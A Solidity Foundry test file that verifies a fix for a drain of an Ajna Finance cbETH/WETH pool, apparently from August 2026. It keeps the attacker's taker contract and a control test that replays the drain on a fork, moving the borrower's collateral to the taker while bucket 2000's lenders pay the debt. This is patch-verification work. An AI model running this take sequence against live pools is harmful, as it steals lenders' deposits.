// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Patch verification for the Ajna Finance cbETH/WETH pool drain (Aug 2026).
//
// The fix (patch/fix.diff): ERC20Pool.bucketTake() refuses a bucket whose price is above the
// neutral price of the auction being taken (new error BucketPriceGtNeutralPrice()). A bucket
// take makes that bucket's lenders pay the BUCKET price for the collateral (directly in a
// deposit take; through the taker's LP reward of (bucket price - auction price) in an arb take),
// so a bucket at index 2000 (~46,860 WETH per cbETH) repaid 49.34 WETH of debt for 1.5 cbETH.
//
// The patched runtime in patch/runtime/<address>.hex is the patched ERC20Pool implementation
// compiled with the on-chain settings (same linked external libraries); it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground runs in
// "Patched" mode. The pool at 0xad24... is a clone that delegates to that implementation.
//
// Run offline: _shared/run_poc.sh 2026-08-AjnaFinance_exp --match-path test/AjnaFinance_patch.sol -vv

interface IAjnaPoolP {
    function bucketTake(address borrower, bool depositTake, uint256 index) external;
    function removeCollateral(uint256 maxAmount, uint256 index) external returns (uint256, uint256);
    function take(address borrower, uint256 maxAmount, address callee, bytes calldata data) external;
    function repayDebt(
        address borrower,
        uint256 maxQuoteTokenAmountToRepay,
        uint256 collateralAmountToPull,
        address collateralReceiver,
        uint256 limitIndex
    ) external;
    function addQuoteToken(uint256 amount, uint256 index, uint256 expiry, bool revertIfBelowLup)
        external
        returns (uint256);
    function borrowerInfo(address borrower) external view returns (uint256 t0Debt, uint256 collateral, uint256 t0Np);
    function auctionInfo(address borrower)
        external
        view
        returns (address, uint256, uint256, uint256 kickTime, uint256 kickMomp, uint256 neutralPrice, address, address, address, bool);
    function bucketInfo(uint256 index)
        external
        view
        returns (uint256 lps, uint256 collateral, uint256 bankruptcyTime, uint256 deposit, uint256 scale);
    function lenderInfo(uint256 index, address lender) external view returns (uint256 lps, uint256 depositTime);
}

IAjnaPoolP constant POOL = IAjnaPoolP(0xad24FC773e125Edb223C38a39657cB64bc7C178e);
address constant POOL_IMPL = 0x05bB4F6362B02F17C1A3F2B047A8b23368269A21; // ERC20Pool logic (patched)
IERC20 constant cbETH = IERC20(0xBe9895146f7AF43049ca1c1AE358B0541Ea49704);
IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
address constant BORROWER = 0x02D329Ebb1DA079A89988366b777aF300DB96F5f; // attacker-controlled

/// The taker from test/AjnaFinance_exp.sol, unchanged.
contract AjnaTakerP {
    uint256 internal constant BUCKET = 2000;

    function bucketTakeLeg(address borrower) external {
        WETH.approve(address(POOL), type(uint256).max);
        POOL.bucketTake(borrower, false, BUCKET);
        POOL.removeCollateral(type(uint256).max, BUCKET);
    }

    function settleLeg(address borrower) external {
        POOL.take(borrower, type(uint256).max, address(this), "");
    }
}

contract AjnaFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x05bb4f6362b02f17c1a3f2b047a8b23368269a21.hex";
    uint256 constant FORK_BLOCK = 25_854_887; // same block as the PoC
    uint256 constant BUCKET = 2000;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(POOL), "AjnaCbethPool");
        vm.label(POOL_IMPL, "ERC20Pool impl");
        vm.label(BORROWER, "AttackerBorrower");
    }

    function _applyPatch() internal {
        vm.etch(POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _neutralPrice() internal view returns (uint256 np) {
        (,,,,, np,,,,) = POOL.auctionInfo(BORROWER);
    }

    /// Control: the unpatched pool is drained exactly as in the PoC.
    function test_vulnerable_selfTakeDrainsCollateral() public {
        AjnaTakerP taker = new AjnaTakerP();
        deal(address(WETH), address(taker), 100 ether);
        (,, , uint256 bucketDepositBefore,) = POOL.bucketInfo(BUCKET);

        taker.bucketTakeLeg(BORROWER);
        taker.settleLeg(BORROWER);
        (, uint256 freed,) = POOL.borrowerInfo(BORROWER);
        vm.prank(BORROWER);
        POOL.repayDebt(BORROWER, 0, freed, address(taker), 7388);

        uint256 cbEthGain = cbETH.balanceOf(address(taker));
        uint256 wethSpent = 100 ether - WETH.balanceOf(address(taker));
        (,, , uint256 bucketDepositAfter,) = POOL.bucketInfo(BUCKET);
        emit log_named_decimal_uint("vulnerable: bucket 2000 deposit spent", bucketDepositBefore - bucketDepositAfter, 18);
        emit log_named_decimal_uint("vulnerable: taker cbETH gained", cbEthGain, 18);
        emit log_named_decimal_uint("vulnerable: taker WETH spent", wethSpent, 18);
        assertGt(cbEthGain, 48 ether, "taker walks away with the borrower's collateral");
        assertLt(wethSpent, 4 ether, "for ~3.47 WETH");
        assertGt(bucketDepositBefore - bucketDepositAfter, 49 ether, "bucket 2000 deposit repaid the debt");
    }

    /// The same attack against the patched pool: the bucket take reverts, nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        AjnaTakerP taker = new AjnaTakerP();
        deal(address(WETH), address(taker), 100 ether);

        (uint256 debtBefore, uint256 collBefore,) = POOL.borrowerInfo(BORROWER);
        (,, , uint256 bucketDepositBefore,) = POOL.bucketInfo(BUCKET);
        uint256 poolCbEthBefore = cbETH.balanceOf(address(POOL));

        // 1. bucketTake against bucket 2000 (price ~46,860 WETH/cbETH vs neutral price ~1.027)
        vm.expectRevert(abi.encodeWithSignature("BucketPriceGtNeutralPrice()"));
        taker.bucketTakeLeg(BORROWER);
        // The deposit-take variant of the same bucket is refused too.
        vm.expectRevert(abi.encodeWithSignature("BucketPriceGtNeutralPrice()"));
        POOL.bucketTake(BORROWER, true, BUCKET);
        // 2. The settling take would now have to pay the whole debt (52.82 WETH incl. the 7%
        //    take penalty) from the taker's WETH; leg 1's approval was rolled back, so it reverts.
        vm.expectRevert(bytes("SafeERC20: low-level call failed"));
        taker.settleLeg(BORROWER);
        // 3. The loan is still in auction, so the borrower cannot pull its collateral.
        vm.prank(BORROWER);
        vm.expectRevert(abi.encodeWithSignature("AuctionActive()"));
        POOL.repayDebt(BORROWER, 0, collBefore, address(taker), 7388);

        (uint256 debtAfter, uint256 collAfter,) = POOL.borrowerInfo(BORROWER);
        (,, , uint256 bucketDepositAfter,) = POOL.bucketInfo(BUCKET);
        emit log_named_decimal_uint("patched: neutral price (WETH/cbETH)", _neutralPrice(), 18);
        emit log_named_decimal_uint("patched: bucket 2000 deposit after", bucketDepositAfter, 18);
        emit log_named_decimal_uint("patched: borrower collateral after", collAfter, 18);
        emit log_named_decimal_uint("patched: taker cbETH", cbETH.balanceOf(address(taker)), 18);
        assertEq(bucketDepositAfter, bucketDepositBefore, "bucket 2000 lenders keep their deposit");
        assertEq(collAfter, collBefore, "collateral still backs the debt");
        assertEq(debtAfter, debtBefore, "debt not repaid by lenders");
        assertEq(cbETH.balanceOf(address(taker)), 0, "no collateral for the taker");
        assertEq(WETH.balanceOf(address(taker)), 100 ether, "taker spent nothing");
        assertEq(cbETH.balanceOf(address(POOL)), poolCbEthBefore, "pool keeps its cbETH");
    }

    /// Honest liquidation still works: once the auction price falls below a bucket priced at or
    /// under the neutral price, a keeper can arb-take into it; a bucket above the neutral price
    /// is refused.
    function test_patched_bucketTakeBelowNeutralPriceStillWorks() public {
        _applyPatch();
        uint256 lowIndex = 4160; // ~0.980 WETH/cbETH  (below the ~1.027 neutral price)
        uint256 highIndex = 4150; // ~1.030 WETH/cbETH (above it)

        address lender = makeAddr("lender");
        deal(address(WETH), lender, 120 ether);
        vm.startPrank(lender);
        WETH.approve(address(POOL), type(uint256).max);
        POOL.addQuoteToken(60 ether, lowIndex, block.timestamp + 1 days, false);
        POOL.addQuoteToken(60 ether, highIndex, block.timestamp + 1 days, false);
        vm.stopPrank();

        // Let the Dutch auction price decay below 0.98 (kick + 6.5 h).
        (,,, uint256 kickTime,,,,,,) = POOL.auctionInfo(BORROWER);
        vm.warp(kickTime + 6.5 hours);

        address keeper = makeAddr("keeper");
        vm.prank(keeper);
        vm.expectRevert(abi.encodeWithSignature("BucketPriceGtNeutralPrice()"));
        POOL.bucketTake(BORROWER, false, highIndex);

        (uint256 t0DebtBefore, uint256 collBefore,) = POOL.borrowerInfo(BORROWER);
        (,, , uint256 depBefore,) = POOL.bucketInfo(lowIndex);
        vm.prank(keeper);
        POOL.bucketTake(BORROWER, false, lowIndex);
        (uint256 t0DebtAfter, uint256 collAfter,) = POOL.borrowerInfo(BORROWER);
        (, uint256 bucketColl,, uint256 depAfter,) = POOL.bucketInfo(lowIndex);
        (uint256 keeperLp,) = POOL.lenderInfo(lowIndex, keeper);

        uint256 paid = depBefore - depAfter;
        // The bucket's lenders give up the deposit spent plus the keeper's LP reward (fresh bucket,
        // 1 LP ~ 1 WETH): their cost per cbETH is at most the bucket price, below the neutral price.
        uint256 lenderCostPerCollateral = (paid + keeperLp) * 1e18 / bucketColl;
        emit log_named_decimal_uint("honest: collateral bought by bucket 4160", bucketColl, 18);
        emit log_named_decimal_uint("honest: deposit spent (auction price x collateral)", paid, 18);
        emit log_named_decimal_uint("honest: keeper LP reward", keeperLp, 18);
        emit log_named_decimal_uint("honest: lenders' cost per cbETH", lenderCostPerCollateral, 18);
        assertEq(collBefore - collAfter, bucketColl, "collateral moved into the bucket");
        assertGt(bucketColl, 0, "the take bought collateral");
        assertLt(t0DebtAfter, t0DebtBefore, "debt repaid from the bucket");
        assertGt(keeperLp, 0, "the keeper earns the arb reward");
        assertLe(lenderCostPerCollateral, _neutralPrice(), "lenders paid no more than the neutral price");
    }
}
